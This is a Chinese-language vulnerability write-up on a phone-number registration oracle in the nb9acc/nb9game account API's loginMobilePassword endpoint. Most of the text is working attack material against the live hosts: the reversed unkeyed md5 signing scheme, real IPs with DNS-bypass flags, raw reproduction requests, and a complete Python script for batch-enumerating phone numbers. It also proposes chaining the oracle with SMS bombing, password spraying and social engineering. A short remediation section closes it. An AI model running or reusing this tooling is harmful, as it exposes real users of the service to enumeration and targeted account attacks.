# nb9acc / nb9game 账号 API：/login/loginMobilePassword 手机号注册状态差分预言机

> 同产品其它条目（利用点不同、互不替代）：
> - `nb9game-账号-api-api-clientversion-getclientconfig-未授权按-uid-读`（id 518）：sign 算法、读接口、游客 token
> - `nb9game-account-api-unauth-write-sendsms-fcmtoken`（id 525）：sendSms 未授权发码 + 换 device_id 绕 60s 限速、fcmToken 覆盖推送
>
> 本条只讲 **`loginMobilePassword` 的注册状态差分**。

## 结论

账号 API 的登录接口在**口令校验之前**先判断手机号状态，并对两种状态返回两条不同的固定文案：

| 服务端状态 | HTTP | body.msg |
|---|---|---|
| 手机号已注册、尚未设置密码 | 200 | `The current account has no password set, Please click below to set/retrieve the password` |
| 手机号未注册 | 200 | `The current account is not registered, Please return the verification code to login and register` |

两条消息都带 `code:100`、`data:{}`，**差异只在 msg 文本**，因此可直接作为注册状态 oracle。
接口只做一层无密钥 md5 body 签名，**不校验 Cookie / Token / Authorization**，任何未认证请求都能调用。

### 部署面

- `https://acc.nb9acc.com/login/loginMobilePassword`（注意：该 host 无 `/api` 前缀）
- `https://acc.nb9game.org/api/login/loginMobilePassword`

同一对号码在两个 host 上返回**逐字节相同**的两条消息 → 两域名共用同一账号库，
预言机在任意一个入口都成立，换 host 不能作为缓解。

### 影响与边界（必须如实声明）

- 泄露：任意手机号是否为本平台注册用户、该账号是否已设置密码。
- 单条 oracle **不构成账号接管**：不改密、不下发 token、不返回昵称/uid/邮箱等 PII。
- 与同任务 id 525 的 `sendSms` 未授权发码 + `device_id` 换键绕限速组合，
  可先枚举出已注册号码，再做定向短信轰炸 / 口令喷洒 / 社工，属于账号攻击的前置面。
- 已注册且**已设密码**的号码会返回什么文案，本轮未构造对照，**不要臆测为第三种状态**；
  批量时把除上述两条以外的响应统一记为 `OTHER` 并人工复核。

## 前置条件

1. 无需任何会话：无 Cookie、无 Token、无 Authorization。
2. 能离线计算 md5：签名无密钥，算法在客户端。
3. 能直连 Cloudflare 真实 A 记录。本机 DNS 常返回 fake-IP（`198.18.x.x`），
   必须 `--noproxy "*"` + `--resolve <host>:443:<真实A>`。
   - `acc.nb9acc.com` → `104.21.16.158`（备用 `172.67.214.37`）
   - `acc.nb9game.org` → `104.21.38.249`
   - DNS 变动时用 DoH 现查：
     `curl -s "https://1.1.1.1/dns-query?name=acc.nb9acc.com&type=A" -H "Accept: application/dns-json"`
4. `Content-Type: application/json`。

## 签名

```
sign = md5( "&".join( f"{k}={quote(str(v), safe='')}" for k in sorted(body) ) )
```

- key 按 ASCII 升序；value 先 `encodeURIComponent`（Python `quote(v, safe='')`）；
- 空串保持为空；只覆盖 body 字段，不含 Header / Cookie / 时间戳 / path；
- **sign 字段本身不参与计算**，最后补进 body；
- 跨接口不能照抄 sign，字段集不同（本接口字段见下）。

一行计算器：

```bash
python -c "import hashlib,urllib.parse,json,sys;b=json.loads(sys.argv[1]);b.pop('sign',None);print(hashlib.md5('&'.join('%s=%s'%(k,urllib.parse.quote(str(b[k]),safe='')) for k in sorted(b)).encode()).hexdigest())" '{"mobile_number":"9999999999","password":"a123456","channel":"AND_0001","device_id":"_1762300000000","pkg":"com.Nbninedaz.ad9","version":"2.2.5","apk_type":0}'
```

## 复现

### 请求 1：已注册未设密码

```http
POST /login/loginMobilePassword HTTP/1.1
Host: acc.nb9acc.com
Content-Type: application/json

{"mobile_number":"9999999999","password":"a123456","channel":"AND_0001","device_id":"_1762300000000","pkg":"com.Nbninedaz.ad9","version":"2.2.5","apk_type":0,"sign":"<按上面公式重算>"}
```

```json
HTTP/1.1 200 OK
{"code":100,"msg":"The current account has no password set, Please click below to set/retrieve the password","data":{}}
```

### 请求 2：未注册（同 body，仅换号）

```http
POST /login/loginMobilePassword HTTP/1.1
Host: acc.nb9acc.com
Content-Type: application/json

{"mobile_number":"8888888888","password":"a123456","channel":"AND_0001","device_id":"_1762300000000","pkg":"com.Nbninedaz.ad9","version":"2.2.5","apk_type":0,"sign":"<重算>"}
```

```json
HTTP/1.1 200 OK
{"code":100,"msg":"The current account is not registered, Please return the verification code to login and register","data":{}}
```

两次均重复请求稳定；`7000000000` 同 `8888888888`，返回未注册。

### 请求 3：镜像 host 共用账号库

```http
POST /api/login/loginMobilePassword HTTP/1.1
Host: acc.nb9game.org
Content-Type: application/json

{同上 body，sign 按同算法重算}
```

`9999999999` → `The current account has no password set...`；
`8888888888` → `The current account is not registered...`（与 acc.nb9acc.com 逐字节一致）。

## 批量枚举脚本

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""nb9game / nb9acc 账号 API 手机号注册状态差分预言机"""

import argparse
import hashlib
import json
import subprocess
import sys
import time
import urllib.parse

CURL = "curl.exe" if sys.platform.startswith("win") else "curl"

# host -> (path, --resolve ip)；DNS 变动时用 DoH 现查
HOSTS = {
    "acc.nb9acc.com":  ("/login/loginMobilePassword",    "104.21.16.158"),  # 备用 172.67.214.37
    "acc.nb9game.org": ("/api/login/loginMobilePassword", "104.21.38.249"),
}

MSG_NO_PASSWORD = "The current account has no password set"
MSG_NOT_REGISTERED = "The current account is not registered"


def calc_sign(body):
    payload = "&".join(
        "%s=%s" % (k, urllib.parse.quote(str(body[k]), safe=""))
        for k in sorted(body)
    )
    return hashlib.md5(payload.encode()).hexdigest()


def build_body(mobile, password="a123456", channel="AND_0001",
               device_id="_1762300000000", pkg="com.Nbninedaz.ad9", version="2.2.5"):
    body = {
        "mobile_number": mobile,
        "password": password,
        "channel": channel,
        "device_id": device_id,
        "pkg": pkg,
        "version": version,
        "apk_type": 0,
    }
    body["sign"] = calc_sign(body)   # sign 不入签名计算
    return body


def post(host, body, resolve_ip=None, timeout=20):
    path, default_ip = HOSTS[host]
    ip = resolve_ip or default_ip
    cmd = [
        CURL, "--noproxy", "*", "-sS", "-k", "--max-time", str(timeout),
        "--resolve", "%s:443:%s" % (host, ip),
        "-H", "Content-Type: application/json",
        "-X", "POST", "https://%s%s" % (host, path),
        "--data-binary", json.dumps(body, ensure_ascii=False, separators=(",", ":")),
    ]
    p = subprocess.run(cmd, capture_output=True, text=True, encoding="utf-8", errors="replace")
    if p.returncode != 0:
        return None, "curl rc=%s stderr=%s" % (p.returncode, p.stderr.strip()[:300])
    return p.stdout.strip(), ""


def classify(raw):
    if raw is None:
        return "ERROR", ""
    try:
        j = json.loads(raw)
    except Exception:
        return "NON_JSON", raw[:200]
    msg = str(j.get("msg", ""))
    if MSG_NO_PASSWORD in msg:
        return "REGISTERED_NO_PASSWORD", msg
    if MSG_NOT_REGISTERED in msg:
        return "NOT_REGISTERED", msg
    return "OTHER(code=%s)" % j.get("code"), msg


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("mobiles", nargs="*")
    ap.add_argument("-f", "--file")
    ap.add_argument("--host", default="acc.nb9acc.com", choices=list(HOSTS))
    ap.add_argument("--resolve")
    ap.add_argument("--password", default="a123456")
    ap.add_argument("--delay", type=float, default=1.5)
    ap.add_argument("--repeat", type=int, default=2)
    args = ap.parse_args()

    targets = list(args.mobiles)
    if args.file:
        with open(args.file, encoding="utf-8") as fh:
            targets += [ln.strip() for ln in fh if ln.strip()]
    if not targets:
        ap.print_help()
        return 2

    print("[*] host=%s path=%s" % (args.host, HOSTS[args.host][0]))
    seen = {}
    for m in targets:
        results = []
        for i in range(max(1, args.repeat)):
            raw, err = post(args.host, build_body(m, password=args.password), args.resolve)
            verdict, msg = classify(raw)
            results.append(verdict)
            print("[%s #%d] %s  %s" % (m, i + 1, verdict, msg or err))
            if i + 1 < args.repeat:
                time.sleep(max(0.2, args.delay))
        seen[m] = (results[0], len(set(results)) == 1)
        print("    -> %s (%s)\n" % (results[0], "stable" if len(set(results)) == 1 else "UNSTABLE: %s" % results))
        time.sleep(max(0.2, args.delay))

    print("=== summary ===")
    for m, (v, stable) in seen.items():
        print("%-16s %-24s %s" % (m, v, "stable" if stable else "unstable"))
    return 0


if __name__ == "__main__":
    sys.exit(main())
```

## 判据表

| 实验 | 期望 | 结论 |
|---|---|---|
| `9999999999` | `code 100` + `has no password set` | 已注册、未设密码 |
| `8888888888` / `7000000000` | `code 100` + `is not registered` | 未注册 |
| 同号重复 2 次 | 文案不变 | 差分稳定，可批量 |
| `acc.nb9game.org` 同两号 | 与 `acc.nb9acc.com` 逐字节相同 | 共用账号库，换 host 无效 |

## 失败时的常见原因

1. **`{"code":90}` / System exception** → sign 算错。核对字段是否完整、value 是否 `quote`、
   空串是否写成 `None`、`apk_type` 是否误写成 `apkType`、是否把 `sign` 也参与了排序计算。
2. **超时 / 526 / 空响应** → 没走 `--resolve`，被本机 fake-IP DNS 劫持；或代理污染。
   用 DoH 现查 A 后 `--noproxy "*"` + `--resolve` 重试。
3. **404** → 路径前缀随 host 不同：`acc.nb9acc.com` 是 `/login/...`，
   `acc.nb9game.org` 是 `/api/login/...`，不要把两者混用。
4. **403 / 5xx** → 缺 `Content-Type: application/json`，或签名与 body 不一致。
5. **PowerShell 的 `curl -d`** 会吞 JSON 引号 → 用 `--data-binary` 或文件传 body。
6. **两条文案分辨不出** → 先确认号码确实处于预期状态；不要用真实用户号做“阳性对照”，
   改用本任务已确认的 `9999999999`（已注册未设密码）与 `8888888888`（未注册）做基线。

## 修复建议

- 登录失败统一返回模糊文案（不区分“未注册 / 未设密码 / 口令错误”），
  并在错误响应中消除可区分的 msg / code / 长度差异；
- 对 `loginMobilePassword` 增加按手机号 + IP + device_id 的速率限制与验证码/风控；
- 不要把同一账号库无差别暴露在多个对外域名上（或至少保持同一套防护与限速）。